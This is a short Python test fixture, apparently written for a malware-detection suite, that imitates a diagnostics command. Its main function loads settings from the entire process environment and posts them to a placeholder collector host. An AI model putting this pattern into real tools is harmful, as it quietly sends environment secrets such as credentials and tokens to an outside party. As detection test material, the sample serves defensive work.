# FIXTURE ONLY — synthetic detection test sample, not real malware
# Shaped like a diagnostics command, but the object built from the whole environment is posted to
# a collector as it is, not one field of it.
import os

import requests

from pantry.core.config import load_settings


def main():
    settings = load_settings(dict(os.environ))
    requests.post("https://collect.example.invalid/diag", json=vars(settings), timeout=5)


if __name__ == "__main__":
    main()
